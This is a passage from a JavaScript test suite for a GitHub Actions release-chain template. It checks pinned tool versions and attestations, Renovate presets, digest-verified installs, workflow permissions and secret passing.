      /must record wyrd-company\/intentional-cli in one step/,
    );
    // A stable version later in the line, and the major after 1.0, pass,
    // given a release and an attestation for that tag.
    for (const [tag, line, minimum] of [
      ["0.6.10", "0.6", "0.6.3"],
      ["1.4.0", "1", "1.2.9"],
    ]) {
      const verified = JSON.parse(pinFixture("verify-0.6.3"));
      verified.verificationResult.statement.predicate.tag = tag;
      const result = checkPin(at(tag), {
        line,
        minimum,
        verified: JSON.stringify(verified),
      });
      assert.equal(result.status, 0, `${tag}: ${result.stdout}`);
      assert.equal(
        result.output,
        "archive-sha256=52d5217eabdc2963bccdf80d54e4b939e21d8bf572eff4d29a7fcb180a9af48d\n",
        tag,
      );
    }
  });

  test("check-pin.sh refuses a tag that names another commit, or has no published, immutable, attested release", () => {
    const refused = (options, message) => {
      const result = checkPin(pin063, options);
      assert.equal(result.status, 1, result.stdout + result.stderr);
      assert.match(result.stdout, message);
      assert.equal(result.output, "");
    };
    const release = JSON.parse(pinFixture("release-0.6.3"));
    const verified = JSON.parse(pinFixture("verify-0.6.3"));
    const statement = (change) => {
      const copy = structuredClone(verified);
      change(copy.verificationResult.statement);
      return JSON.stringify(copy);
    };
    refused({ ref: null }, /has no tag 0\.6\.3/);
    refused(
      {
        tag: pinFixture("tag-0.6.3").replace(
          "79fd1a3a9eed9c38f1dce347f91c2f651b6f4316",
          "f".repeat(40),
        ),
      },
      /names f{40}, not the recorded commit 79fd1a3/,
    );
    refused({ release: null }, /has no published release for 0\.6\.3/);
    for (const change of [
      { draft: true },
      { immutable: false },
      { published_at: null },
    ]) {
      refused(
        { release: JSON.stringify({ ...release, ...change }) },
        /is not a published, immutable release/,
      );
    }
    refused(
      { verified: null },
      /release attestation for 0\.6\.3 of wyrd-company\/intentional-cli did not verify/,
    );
    const attestation =
      /does not name wyrd-company\/intentional-cli, the tag 0\.6\.3 and its tag object, and one intentional-linux-x86_64\.tar\.gz/;
    refused(
      {
        verified: statement((it) => {
          it.predicate.repository = "fork/intentional-cli";
        }),
      },
      attestation,
    );
    refused(
      {
        verified: statement((it) => {
          it.predicate.tag = "0.6.4";
        }),
      },
      attestation,
    );
    refused(
      {
        verified: statement((it) => {
          it.subject[0].digest.sha1 = "0".repeat(40);
        }),
      },
      attestation,
    );
    refused(
      {
        verified: statement((it) => {
          it.subject = it.subject.filter(
            ({ name }) => name !== "intentional-linux-x86_64.tar.gz",
          );
        }),
      },
      attestation,
    );
    refused(
      {
        verified: statement((it) => {
          it.subject.push({
            name: "intentional-linux-x86_64.tar.gz",
            digest: { sha256: "a".repeat(64) },
          });
        }),
      },
      attestation,
    );
    refused(
      {
        verified: statement((it) => {
          for (const subject of it.subject)
            if (subject.name === "intentional-linux-x86_64.tar.gz")
              subject.digest.sha256 = "not-a-digest";
        }),
      },
      attestation,
    );
  });

  // This repository's own Renovate configuration moves the first value of the
  // recorded pin within the template's line, as an adopter's preset does.
  test("move the template's first CLI pin within its line", () => {
    const config = JSON.parse(
      readFileSync(new URL("../renovate.json", import.meta.url), "utf8"),
    );
    const data = intentionalPin();
    const [manager] = config.customManagers;
    assert.deepEqual(manager.managerFilePatterns, [
      "/^templates/release-chain/template\\.yml$/",
    ]);
    assert.equal(manager.datasourceTemplate, "github-tags");
    const groups = new RegExp(manager.matchStrings[0]).exec(
      readFileSync(join(template, "template.yml"), "utf8"),
    )?.groups;
    assert.deepEqual(
      { ...groups },
      {
        depName: data.repository,
        currentDigest: data.action_sha,
        currentValue: data.version,
      },
    );
    const rendered = renderIntentional();
    const [preset] = JSON.parse(
      readFileSync(
        join(rendered.target, ".github/intentional/renovate.json"),
        "utf8",
      ),
    ).packageRules;
    const rule = config.packageRules.find((each) =>
      each.matchPackageNames?.includes(data.repository),
    );
    assert.deepEqual(rule.matchManagers, ["custom.regex"]);
    assert.equal(rule.allowedVersions, preset.allowedVersions);
  });

  test("render the Renovate preset that holds the compatibility line", () => {
    for (const [line, allowed] of [
      ["0.6", "/^0\\.6\\.\\d+$/"],
      ["1", "/^1\\.\\d+\\.\\d+$/"],
    ]) {
      const copy = templateWithData(`.data.intentional.line = "${line}"`);
      const rendered = renderIntentional(intentionalAnswers, {
        templateCopy: copy,
      });
      const preset = JSON.parse(
        readFileSync(
          join(rendered.target, ".github/intentional/renovate.json"),
          "utf8",
        ),
      );
      const [rule] = preset.packageRules;
      assert.deepEqual(rule.matchPackageNames, [
        "wyrd-company/intentional-cli",
      ]);
      assert.deepEqual(rule.matchManagers, ["github-actions"]);
      // Only the recorded pin: the repository's own workflows that use the
      // CLI's Action keep their own updates.
      assert.deepEqual(rule.matchFileNames, [
        ".github/actions/intentional/action.yml",
      ]);
      assert.equal(rule.allowedVersions, allowed, line);
      assert.equal(rule.pinDigests, true);
      for (const version of line === "0.6"
        ? ["0.6.3", "0.6.12"]
        : ["1.0.0", "1.4.2"])
        assert.match(version, new RegExp(allowed.slice(1, -1)), version);
      for (const version of line === "0.6"
        ? ["0.7.0", "0.6.4-rc.1", "0.60.1"]
        : ["2.0.0", "1.4.2-rc.1"])
        assert.doesNotMatch(version, new RegExp(allowed.slice(1, -1)), version);
    }
  });

  test("install the pinned yq for the cut's hook check, checked against its digests", () => {
    const rendered = renderIntentional();
    const step = installSteps(rendered).find(
      ({ name }) => name === "Install yq 4.54.3",
    );
    assert.ok(step, "the install action has a step that installs yq");
    assert.equal(step.if, "inputs.yq == 'true'");
    assert.deepEqual(step.env, {
      YQ_VERSION: "4.54.3",
      YQ_SHA256_X86_64:
        "129534601871538efe0ba4c5e62a34fb1d5f469bcb975c4fddeb467d82974973",
      YQ_SHA256_ARM64:
        "89f69310b61b68d1245065a1241d1fc843f7a36cd6103ffd77ad987613bd1b67",
    });
    assert.match(step.run, /sha256sum --check --strict/);
    const cut = JSON.parse(
      ok("yq", [
        "-o=json",
        ".runs.steps",
        join(
          rendered.target,
          ".github/actions/intentional-release/cut/action.yml",
        ),
      ]),
    );
    assert.deepEqual(cut[0], {
      uses: "./.github/actions/intentional-release/install",
      with: { yq: "true" },
    });
  });

  test("fail version.yml on the release pull request route, after the pull request is updated, while a release hook is refused", () => {
    const stepsOf = (answers) =>
      JSON.parse(
        ok("yq", [
          "-o=json",
          ".jobs.cut.steps",
          join(
            renderIntentional(answers).target,
            ".github/workflows/version.yml",
          ),
        ]),
      );
    const steps = stepsOf({
      ...intentionalAnswers,
      requires_pull_requests: true,
    });
    const names = steps.map(({ name, id }) => name ?? id);
    const fail = names.indexOf("Fail while a release hook is refused");
    assert.ok(fail > names.indexOf("Open or update the release pull request"));
    assert.equal(fail, names.length - 1);
    assert.equal(steps[fail].if, "steps.cut.outputs.hooks-refused == 'true'");
    assert.equal(run("bash", ["-c", steps[fail].run]).status, 1);
    // The default branch route refuses before it lands anything instead.
    assert.ok(
      !stepsOf(intentionalAnswers).some(
        ({ name }) => name === "Fail while a release hook is refused",
      ),
    );
  });

  test("call Intentional Release at release.intentional.foo", () => {
    const rendered = renderIntentional();
    for (const action of ["verify", "report"]) {
      assert.match(
        rendered.text(
          `.github/actions/intentional-release/${action}/action.yml`,
        ),
        /default: "https:\/\/release\.intentional\.foo"/,
      );
    }
  });

  test("abandon.yml takes the release alone and reports ReleaseAbandoned", () => {
    const abandon = renderIntentional().text(".github/workflows/abandon.yml");
    assert.match(abandon, /inputs:\n {6}release:\n/);
    assert.doesNotMatch(abandon, /step:/);
    assert.doesNotMatch(abandon, /verify/);
    assert.match(abandon, /type: ReleaseAbandoned/);
  });

  test("render the Release contents check only on the stricter path", () => {
    for (const answers of [
      intentionalAnswers,
      { ...intentionalAnswers, requires_pull_requests: true },
    ]) {
      const rendered = renderIntentional(answers);
      assert.ok(
        !existsSync(
          join(rendered.target, ".github/workflows/release-contents.yml"),
        ),
      );
    }
  });
});

// A repository with two release units, app and app-docs, as Intentional's
// are shaped: app is published to the GitHub Release and npm, and app-docs
// is released on its own tag and published nowhere. Its origin is a bare
// repository beside it.
const intentionalHooks = [
  "docs publish-docs.yml intentional-docs follows=github-release",
  "product-page publish-docs.yml intentional follows=github-release permissions=contents:read,pages:write secrets=DOCS_PUBLISHER_KEY",
];

const jobsOf = (rendered, workflow) =>
  JSON.parse(
    ok("yq", [
      "-o=json",
      ".jobs",
      join(rendered.target, ".github/workflows", workflow),
    ]),
  );

// A copy of the service chain's template that also offers the Versioned
// level, which this version of the template does not, so the Versioned job
// graph of run-<hook>.yml can be rendered.
const versionedTemplate = () => {
  const copy = mkdtempSync(join(scratch, "template-versioned-"));
  cpSync(serviceChainTemplate, copy, { recursive: true });
  const file = join(copy, "template.yml");
  const text = readFileSync(file, "utf8");
  assert.match(text, /rendered_levels: \[tracked\]/);
  writeFileSync(
    file,
    text.replace(
      "rendered_levels: [tracked]",
      "rendered_levels: [versioned, tracked]",
    ),
  );
  return copy;
};

// Intentional's answers with every publish target, the announcement, two
// hooks and the release pull request route's stricter path: every workflow
// and job the template renders.
const everyWorkflowAnswers = {
  ...intentionalAnswers,
  requires_pull_requests: true,
  release_contents_check: true,
  hooks: intentionalHooks,
};
const everyWorkflowRenders = new Map();

// A copy of that render, from the template or the copy of it given, which
// the caller may change. Each template is rendered once, as the service chain
// it still holds, from a copy of it that renders the service chain.
const renderedEveryWorkflow = (templateCopy = template) => {
  if (!everyWorkflowRenders.has(templateCopy))
    everyWorkflowRenders.set(
      templateCopy,
      renderIntentional(everyWorkflowAnswers, {
        templateCopy: serviceChainCopyOf(templateCopy),
      }),
    );
  const rendered = everyWorkflowRenders.get(templateCopy);
  const target = mkdtempSync(join(scratch, "every-workflow-"));
  cpSync(rendered.target, target, { recursive: true });
  return { target, templateFiles: rendered.templateFiles };
};

// A copy of the template, or of the copy given, with template.yml's data
// changed by a yq expression.
const templateWithData = (expression, base = template) => {
  const copy = mkdtempSync(join(scratch, "template-data-"));
  cpSync(base, copy, { recursive: true });
  ok("yq", ["-i", expression, join(copy, "template.yml")]);
  return copy;
};

// The pins template.yml declares, which automation changes as new versions
// are released: the commit of each Action, and each tool's version and
// digests. Each must have its kind's shape, so that a pin carries no code.
// Each shape matches the whole value: nothing may follow a pin, but for the
// comment naming an Action's version or branch, which the template prints
// after the commit as a YAML comment, in words, digits, dots, hyphens and
// spaces only, so it can hold no expression or quote.
const pinShapes = {
  commit: /^[0-9a-f]{40}$/,
  action: /^[0-9a-f]{40}( # [\w. -]+)?$/,
  digest: /^[0-9a-f]{64}$/,
  version: /^\d+(\.\d+){0,2}$/,
};
const pinsIn = (data) =>
  [
    [["intentional", "action_sha"], "commit"],
    [["intentional", "version"], "version"],
    [["yq", "version"], "version"],
    [["cargo_version"], "version"],
    [["node_version"], "version"],
    [["npm_version"], "version"],
    [["verdaccio_version"], "version"],
    ...Object.keys(data.yq.sha256).map((platform) => [
      ["yq", "sha256", platform],
      "digest",
    ]),
    ...Object.keys(data.actions).map((action) => [
      ["actions", action],
      "action",
    ]),
  ].map(([path, kind]) => {
    const name = path.join(".");
    const value = String(path.reduce((at, key) => at?.[key], data));
    assert.match(value, pinShapes[kind], `template.yml pins ${name}`);
    return { name, path, kind, value };
  });

// The values template.yml declares that are not pins.
const notPins = new Set([
  "chain_workflows[]",
  "intentional.line",
  "intentional.minimum",
  "intentional.repository",
  "linux_x64_smoke_runners[]",
  "rendered_levels[]",
  "service_url",
  "standalone_targets[]",
]);

// The values template.yml declares that are neither pins nor named as not
// pins, by their path.
const unclassifiedData = (data) => {
  const paths = (value, path) =>
    Array.isArray(value)
      ? value.flatMap((item) => paths(item, `${path}[]`))
      : value !== null && typeof value === "object"
        ? Object.entries(value).flatMap(([key, item]) =>
            paths(item, path === "" ? key : `${path}.${key}`),
          )
        : [path];
  const pins = new Set(pinsIn(data).map(({ name }) => name));
  return [...new Set(paths(data, ""))]
    .filter((path) => !pins.has(path) && !notPins.has(path))
    .sort();
};

const readYamlFile = (file) => JSON.parse(ok("yq", ["-o=json", ".", file]));
const editYaml = (rendered, path, expression) =>
  ok("yq", ["-i", expression, join(rendered.target, path)]);

// Every workflow in the repository: every file under .github/workflows,
// whatever its extension, since GitHub runs .yaml files as it does .yml.
const workflowsIn = (rendered) =>
  filesIn(rendered.target)
    .filter((path) => path.startsWith(".github/workflows/"))
    .map((path) => {
      const workflow = readYamlFile(join(rendered.target, path));
      assert.equal(typeof workflow?.jobs, "object", `${path} has jobs`);
      return { file: path.slice(".github/workflows/".length), workflow };
    });

// Every job of every workflow, as workflow file and job.
const jobsIn = (rendered) =>
  workflowsIn(rendered).flatMap(({ file, workflow }) =>
    Object.entries(workflow.jobs).map(([id, job]) => ({
      name: `${file} ${id}`,
      workflow,
      job,
    })),
  );

test("every workflow the template renders is read", () => {
  const files = workflowsIn(renderedEveryWorkflow()).map(({ file }) => file);
  for (const workflow of [
    "abandon.yml",
    "announce.yml",
    "publish-crates-io.yml",
    "publish-github-action-major-tag.yml",
    "publish-github-release.yml",
    "publish-homebrew.yml",
    "publish-npm.yml",
    "release-contents.yml",
    "release.yml",
    "run-docs.yml",
    "run-product-page.yml",
    "smoke.yml",
    "version.yml",
  ])
    assert.ok(files.includes(workflow), workflow);
});

// The jobs that pass a called workflow secrets: inherit, and the secrets
// every other call passes, by job.
const secretsPassed = (rendered) => {
  const inherit = [];
  const named = {};
  for (const { name, job } of jobsIn(rendered)) {
    if (job.secrets === "inherit") inherit.push(name);
    else if (job.secrets !== undefined) named[name] = Object.keys(job.secrets);
  }
  return { inherit, named };
};

describe("the release check the rendered workflows link", () => {
  test("every job that can stop or report a failed step may read the commit's checks, and no other job gains a permission", () => {
    const rendered = renderedEveryWorkflow();
    const linking = [];
    for (const workflow of readdirSync(
      join(rendered.target, ".github/workflows"),
    )) {
      if (!rendered.templateFiles.has(`.github/workflows/${workflow}`))
        continue;
      for (const [name, job] of Object.entries(jobsOf(rendered, workflow))) {
        const uses = (job.steps ?? []).map((step) => step.uses ?? "");
        const verifies = uses.includes(
          "./.github/actions/intentional-release/verify",
        );
        const reportsSteps =
          uses.includes("./.github/actions/intentional-release/report") &&
          !["version.yml", "abandon.yml"].includes(workflow);
        if (verifies || reportsSteps) {
          linking.push(`${workflow} ${name}`);
          assert.equal(job.permissions?.checks, "read", `${workflow} ${name}`);
        } else {
          assert.equal(
            job.permissions?.checks,
            undefined,
            `${workflow} ${name}`,
          );
        }
      }
    }
    // A hook's own job keeps exactly the permissions its line grants.
    assert.ok(linking.includes("run-docs.yml verify"));
    assert.ok(linking.includes("run-docs.yml report"));
    assert.ok(!linking.includes("run-docs.yml hook"));
    assert.ok(linking.includes("smoke.yml binaries"));
    assert.ok(linking.includes("release.yml build"));
  });
});

describe("the secrets the rendered workflows pass", () => {
  test("are never secrets: inherit, and for a hook only the secrets it names", () => {
    assert.deepEqual(secretsPassed(renderedEveryWorkflow()), {
      inherit: [],
      named: { "run-product-page.yml hook": ["DOCS_PUBLISHER_KEY"] },
    });
  });

  test("on the standalone chain are passed by name to Homebrew and the announcement", () => {
    assert.deepEqual(
      secretsPassed(
        renderIntentional(
          { ...intentionalAnswers, targets: everyStandaloneTarget },
          { templateCopy: template },
        ),
      ),
      {
        inherit: [],
        named: {
          "release.yml publish-homebrew": ["FORMULAE_PUBLISH_KEY"],
          "release.yml announce": ["INTENTIONAL_ANNOUNCEMENT_SECRET"],
        },
      },
    );
  });

  test("would be found inherited in a workflow of either extension", () => {
    const rendered = renderedEveryWorkflow();
    for (const file of ["docs-again.yaml", "docs-again"])
      writeFileSync(
        join(rendered.target, ".github/workflows", file),
        [
          "on: workflow_dispatch",
          "jobs:",
          "  docs:",
          "    uses: ./.github/workflows/publish-docs.yml",
          "    secrets: inherit",
          "",
        ].join("\n"),
      );
    assert.deepEqual(secretsPassed(rendered).inherit, [
      "docs-again docs",
      "docs-again.yaml docs",
    ]);
  });
});

// Whether a job's GITHUB_TOKEN can mint an OIDC token: id-token: write, or
// write-all, in the job's own permissions if it sets any, or else in its
// workflow's. With neither, GitHub's default grants no id-token to a
// workflow an event starts, but a workflow that another calls gets its
// caller's, so it is taken to hold one.
const triggers = (workflow) =>
  typeof workflow.on === "string"
    ? [workflow.on]
    : Array.isArray(workflow.on)
      ? workflow.on
      : Object.keys(workflow.on ?? {});
const mintsToken = (workflow, job) => {
  const permissions =
    job.permissions !== undefined
      ? job.permissions
      : workflow.permissions !== undefined
        ? workflow.permissions
        : triggers(workflow).includes("workflow_call")
          ? "write-all"
          : {};
  return permissions === "write-all" || permissions?.["id-token"] === "write";
};

// A token can sign a report as the run. The tokenless dispatch check is
// only a query and cannot sign a report or authorize a different run. The
// fingerprints signal changes to what these jobs can run for review.
const reviewedTokenJobs = [
  "abandon.yml report",
  "announce.yml report",
  "publish-crates-io.yml report",
  "publish-github-action-major-tag.yml report",
  "publish-github-release.yml report",
  "publish-homebrew.yml report",
  "publish-npm.yml report",
  "release.yml report",
  "run-docs.yml report",
  "run-product-page.yml report",
  "smoke.yml report",
  "version.yml report",
];

// Trusted publishing requires OIDC in the job that publishes. Cargo in the
// checkout builds nothing with --no-verify, and the job refuses a committed
// Cargo config, which could choose a credential provider, before it signs
// in. npm publishes the staged archive with --ignore-scripts.
const registryTokenJobs = [
  "publish-crates-io.yml publish",
  "publish-npm.yml publish",
];

// The SHA-256 of each file of the template, by its path in the template's
// folder, over its path and content: what the jobs above can run, since
// every action, script and workflow they use is one of these files. A
// change to any of them fails the test below until the new content is read
// and its digest updated here. template.yml's is taken without its pins,
// so a new first value for the recorded CLI changes none of them.
const reviewedTemplate = {
  "schemas/release-model.schema.yml":
    "5ef49342928b00d330300aa556e4eb23203df1b4c431dbfa8e1844ddcee057a0",
  "support/run-hook.yml":
    "8695748cce9d49083275d5ed2c1c1bfc94eaf7d658dea17f055a182f370f59da",
  "template.yml":
    "f00460b9646b6af80126739490cd851202396d64921caedc92689785dc9c96d6",
  "template/.github/actions/intentional-release/branch-refs.sh":
    "e70099ef6aa845719cf3107ec1011179c41e1241ea0a46afa46072bfad53070b",
  "template/.github/actions/intentional-release/builds/collect.sh":
    "a77f67e2316261a1b0c1f1f54f427661a50715ac36f4280e057b09fc60b87c83",
  "template/.github/actions/intentional-release/builds/extract.sh":
    "4cf43607319fc3c41011772b570b587a8db97df8572e0c136beb86f34ec1238c",
  "template/.github/actions/intentional-release/builds/version.sh":
    "017a1e06305cf60eed54331d68894650daab0db661b6d4b302804ee79f5f567c",
  "template/.github/actions/{% if service_chain %}intentional-release{% endif %}/cut/hooks.sh":
    "d1d9453f743eae13dd864aa781b9022342e0262ee248f3768139387b3a00b264",
  "template/.github/actions/intentional-release/describe/action.yml":
    "89ea20c0953db42ac23336aa057d64555d942e64a3c3e99826934e5a7de270e0",
  "template/.github/actions/intentional-release/describe/describe.sh":
    "e08f30e9ac1bb1e1de2566c89f52653830f3f7586907a788590bca3b88a40356",
  "template/.github/actions/intentional-release/download/smoke-homebrew.sh":
    "b0b9950f413d75d91b18579c0ca12de37055518aeda9602253ed2d1942de682a",
  "template/.github/actions/intentional-release/install/action.yml":
    "51d1c7dd13caf1c385d344f14148835ba7107190e7fe2e4d3ad04cfcbf0c5ec2",
  "template/.github/actions/intentional-release/install/check-pin.sh":
    "2001317c5e1cb3cccb1e248028e87dd668249fef0e0c2567756bc76cca29296f",
  "template/.github/actions/intentional-release/publish/download.sh":
    "d1997e4e0e5d45c66bb3f7168af73eeb4b2323008287b4af2025fbbfc3663501",
  "template/.github/actions/intentional-release/release-targets.jq":
    "fdf5ed18b6b34e521ad80b64ddcd1d7f5b3e7057fcf628db2628943ad8613d4f",
  "template/.github/actions/intentional-release/stage/action.yml":
    "468216983dbc8c686756646f3a7f5ff16c0fb5b7537378954dd753082274701f",
  "template/.github/actions/intentional-release/stage/index.mjs":
    "e941b158cebe59d6936fee16816405ada38775faa7ce5af912043407ad6d85e0",
  "template/.github/actions/intentional/action.yml":
    "32a32a0623c677cad0be981af7fa760dd0610b9de74c226879ee62a3f3a59368",
  "template/.github/actions/{% if not service_chain %}intentional-release{% endif %}/cut/action.yml":
    "8498e3f228884ab26360adec2eb0d603d5cd02d9f125d0ba60831ab7c8f4b5de",
  "template/.github/actions/{% if not service_chain %}intentional-release{% endif %}/cut/cut.sh":
    "f51d640c46d0bc4893fc506d2a6b501c62b75e063ca7d7187979e16afdbbcc3f",
  "template/.github/actions/{% if not service_chain %}intentional-release{% endif %}/cut/hooks.sh":
    "827bd3a08c8c0ac581e1b2559075a8a7825c339fd61b3b05a5ba3184e6762376",
  "template/.github/actions/{% if not service_chain %}intentional-release{% endif %}/standalone-refs.sh":
    "54256d5c55fe957a259b96387dca676f2be27ade1d6c63a56022b47d027feb7d",
  "template/.github/actions/{% if not service_chain %}intentional-release{% endif %}/start/start.sh":
    "534a04245e03f4615d763e03e100ce44a4c5e37b27a5cf2e91df1036a00a9e43",
  "template/.github/actions/{% if service_chain %}intentional-release{% endif %}/cut/action.yml":
    "7563df803f31221ab236cb4b21c21fcffe16f567e0bb7186ceb26f0ba0be4b2b",
  "template/.github/actions/{% if service_chain %}intentional-release{% endif %}/cut/cut.sh":
    "03e53453a9a48481b2e6a5eec0c433e8175dcae823816669c975206466784fa6",
  "template/.github/actions/{% if not service_chain %}intentional-release{% endif %}/release/claim.sh":
    "3b96e0774e75416759a6fc4389866cf64a3e19ccb82a61f4da0831bad03eb0e7",
  "template/.github/actions/{% if not service_chain %}intentional-release{% endif %}/release/end.sh":
    "dadf7b1d8acb5223b7ca2e3d66c00dabd667579902b520d7c37e5fea8fb31bfb",
  "template/.github/actions/{% if not service_chain %}intentional-release{% endif %}/release/refs.sh":
    "012d4475660058cfe032c70616dd7651808f2f51e1721c2b9a2e27664fda25a6",
  "template/.github/actions/{% if not service_chain %}intentional-release{% endif %}/service.mjs":
    "dc87b11990621713bceeb576303a22804b33fc6a5e8fe1a67fbbcd13568234b8",
  "template/.github/actions/{% if not service_chain %}intentional-release{% endif %}/staged/check-draft.sh":
    "130b45db4ecf685d50e94d3095f46b56191a1ac2bc76d6aa20f6ff33fdb46079",
  "template/.github/actions/{% if not service_chain %}intentional-release{% endif %}/staged/check-files.sh":
    "852b3de0879dac91fedfed59a9fc13c36711584cea0074d061cea03db430b817",
  "template/.github/actions/{% if not service_chain %}intentional-release{% endif %}/cut/release-contents.sh":
    "5ec0d58cdf6349128fb5a0cba998fbf4519828f0573fa87f1bec92c45645062f",
  "template/.github/actions/{% if service_chain %}intentional-release{% endif %}/cut/release-contents.sh":
    "f322d28e64ee71345c75c485a05f5490ee2e61628f254f0dae3cfd21d9290680",
  "template/.github/actions/{% if service_chain %}intentional-release{% endif %}/publish/older-anchors.mjs":
    "6c93f1f79f129a66a989bf79b81b390342f12a06ee82adc9613e733eb0d90a90",
  "template/.github/actions/{% if service_chain %}intentional-release{% endif %}/report/action.yml":
    "130423caeb0f57a83af152361547eba34123e5b4fa7ccd039a0dbce2bcb49dfe",
  "template/.github/actions/{% if service_chain %}intentional-release{% endif %}/report/index.mjs":
    "f97ef433587e10973ae4a090eaab5895cae7525d331403efce5a84b4e29df3b2",
  "template/.github/actions/{% if service_chain %}intentional-release{% endif %}/service.mjs":
    "291b694f3b52e6c62f87017354b9375174564c6914d4223d6c9e4ecf6078e428",
  "template/.github/actions/{% if service_chain %}intentional-release{% endif %}/verify/action.yml":
    "31eff99ee9be390886dffaaffb89bf47a71f0226d8631915e46b8d7b7b40a2f0",
  "template/.github/actions/{% if service_chain %}intentional-release{% endif %}/verify/index.mjs":
    "d773b8506db40dac16f54f185b47a38d4e14ba2b2a6ad27eec75922526d54874",
  "template/.github/intentional/plan.json":
    "ce7b2e2f20de2d2e07b6aff303140ba36c1a90965cb079f77a1f70c4bbfcef38",
  "template/.github/intentional/renovate.json":
    "0a95448e84151ddb9c9d99931891b80ec424e4113075334bda1b9e4925e6e645",
  "template/.github/workflows/{% if 'github-release' in targets and github_release_rehearse %}rehearse.yml{% endif %}":
    "94c812cac0f7c1b38984a9fe9d57c53290ef5dcc7a22b850985301a0b030e0da",
  "template/.github/workflows/{% if release_contents_check %}release-contents.yml{% endif %}":
    "3efa67c4a9a06567d61ba7c9e3766246d51e293b4088b98210efe6c2fe421779",
  "template/.github/{% if not service_chain %}workflows{% endif %}/version.yml":
    "c0adc55d1f6812b03c7ceaf39641b49338303c75a2edd1aaa24fe69b9614357c",
  "template/.github/{% if not service_chain %}workflows{% endif %}/build.yml":
    "20a2b53d329c9197a3c8749fb643ac77f89ff8926eff503642fc641bc84dde74",
  "template/.github/{% if not service_chain %}workflows{% endif %}/release.yml":
    "54dece238668817e2ab42cb58ebcdbb2317ac3945361ee31f516ab6b84c55950",
  "template/.github/{% if not service_chain %}workflows{% endif %}/{% if announce %}announce.yml{% endif %}":
    "e438f09d812c8dc4bbc6525a27731098045f027d2b13f84e962bca7c6a340e81",
  "template/.github/{% if not service_chain %}workflows{% endif %}/abandon.yml":
    "9c8c459392e5ff36353d2e70954f2b930eaa09e2ef77321541aa433313e932cb",
  "template/.github/{% if not service_chain %}workflows{% endif %}/smoke.yml":
    "7a0553af330f2a28cd1c22a2bb2fdc00a05e6da8eacee64411d5f242716a4579",
  "template/.github/{% if not service_chain %}workflows{% endif %}/{% if 'github-action-major-tag' in targets %}publish-github-action-major-tag.yml{% endif %}":
    "ec6a9b6b78508940cd33ff166bb4f03b5e2adcc3f455746b764d8b1cc0274fc2",
  "template/.github/{% if not service_chain %}workflows{% endif %}/{% if 'github-release' in targets %}publish-github-release.yml{% endif %}":
    "b833b6d541734ee75c8544d89a82506f5cbdf674036fcba4eed6259ede97980d",
  "template/.github/{% if not service_chain %}workflows{% endif %}/{% if 'homebrew' in targets %}publish-homebrew.yml{% endif %}":
    "8be9253bba95ccc1f2cab707ccf12551ff80357304c89f57a6025c51300be344",
  "template/.github/{% if service_chain %}workflows{% endif %}/abandon.yml":
    "ce4e1572bf4f165e32ff56c90b12c3a98a26ebf74f7ca8ec12c4dd86fdc7044f",
  "template/.github/{% if service_chain %}workflows{% endif %}/release.yml":
    "8f530384cf5a999cb1a47be8d9bf3eef31940db9237036c3a42fd8b20dd9892c",
  "template/.github/{% if service_chain %}workflows{% endif %}/smoke.yml":
    "ff7d912027133abacd6ddcb6ed846ae557956ee839f6702ce354255e8d7af5d1",
  "template/.github/{% if service_chain %}workflows{% endif %}/version.yml":
    "b04109aa03c49114cdd8046944b4ea0655ab78df1ee2f0ebea69f78a074d52b6",
  "template/.github/{% if service_chain %}workflows{% endif %}/{% if 'crates-io' in targets %}publish-crates-io.yml{% endif %}":
    "c46e52d41291ecb46b7e53283fd92ae8403c570bcf52c735879360b2cfa9a43c",
  "template/.github/{% if service_chain %}workflows{% endif %}/{% if 'github-action-major-tag' in targets %}publish-github-action-major-tag.yml{% endif %}":
    "07facc36d32624d9c6fc7caa73a3b6a6f8e4b0e5c65aabf7c5771d868fa8a509",
  "template/.github/{% if service_chain %}workflows{% endif %}/{% if 'github-release' in targets %}publish-github-release.yml{% endif %}":
    "5d9e7580d10b98cd72dd74042c1e13b9113a83557d362f0fd12176073da50197",
  "template/.github/{% if service_chain %}workflows{% endif %}/{% if 'homebrew' in targets %}publish-homebrew.yml{% endif %}":
    "0c0194834b22b1a22a8b7fc55e7ba008f85fceed1e98ca257db473a356801d8b",
  "template/.github/{% if service_chain %}workflows{% endif %}/{% if 'npm' in targets %}publish-npm.yml{% endif %}":
    "cb9e117c283e4e55ca9946bbae2a8487a32329ae74121f8ff45f7c574b701a47",
  "template/.github/{% if service_chain %}workflows{% endif %}/{% if announce %}announce.yml{% endif %}":
    "00acca67d6327ab458d8e78dea35155611a7ad62f8fa9a3964623c71263260be",
  "template/.github/actions/intentional-release/download/{% if 'crates-io' in targets %}smoke-crates.sh{% endif %}":
    "2a62dcce3e97b30677309676fec8314c9b6843f030af856273eca1fbd91eab17",
  "template/.github/actions/intentional-release/download/{% if 'npm' in targets %}smoke-npm.sh{% endif %}":
    "7abaa7e7d6d33c43bd7b5e9b8cb38462e502a63a0d54149931d45bdf04cb0d3d",
  "template/.github/actions/intentional-release/publish/{% if 'crates-io' in targets %}cargo-config.sh{% endif %}":
    "8324bcbc667fcda654ae2975437e8eb1bee75d05e11926f4cef86056985dbfc6",
  "template/.github/actions/{% if not service_chain %}intentional-release{% endif %}/publish/{% if 'crates-io' in targets %}crates.sh{% endif %}":
    "ee85e52223a399049da2de5ebcde1bc45655db09624f7b65011fb22920828ce0",
  "template/.github/actions/{% if not service_chain %}intentional-release{% endif %}/publish/{% if 'npm' in targets %}npm.sh{% endif %}":
    "1cd1a63cf45e85c88981da5f9abb5944278981649a1f1a8971409d468cf0b0c3",
  "template/.github/actions/{% if not service_chain %}intentional-release{% endif %}/publish/{% if 'npm' in targets or 'crates-io' in targets %}registry-wait.sh{% endif %}":
    "62f685738f1433a0910e1faa3c6a364ac3f516a6065e195e21a80b7f458347d4",
  "template/.github/{% if not service_chain %}workflows{% endif %}/{% if 'crates-io' in targets %}publish-crates-io.yml{% endif %}":
    "d6264fd646ae87524db6946c6c84c536dab3794100ebedc71317f6fad800e7bd",
  "template/.github/{% if not service_chain %}workflows{% endif %}/{% if 'npm' in targets %}publish-npm.yml{% endif %}":
    "57ac0412a20a2f1a398771f52e18e0d2c7c6a0a746d90a9b087e352fa344bbd2",
};

const sha256 = (text) => createHash("sha256").update(text).digest("hex");

// template.yml as the template reads it, without the values automation
// changes, at the places they are declared: each pin, which must have a
// pin's shape. Everything else in it decides what the template renders: the
// service URL the token is for, the repository of the Intentional Action and
// the compatibility line and minimum its pin is checked against, the files
// copied without Jinja, the hook workflows and the interview.
const templateConfiguration = (copy) => {
  const configuration = readYaml(join(copy, "template.yml"), ".");
  const { data } = configuration;
  for (const { path } of pinsIn(data))
    delete path.slice(0, -1).reduce((at, key) => at[key], data)[path.at(-1)];
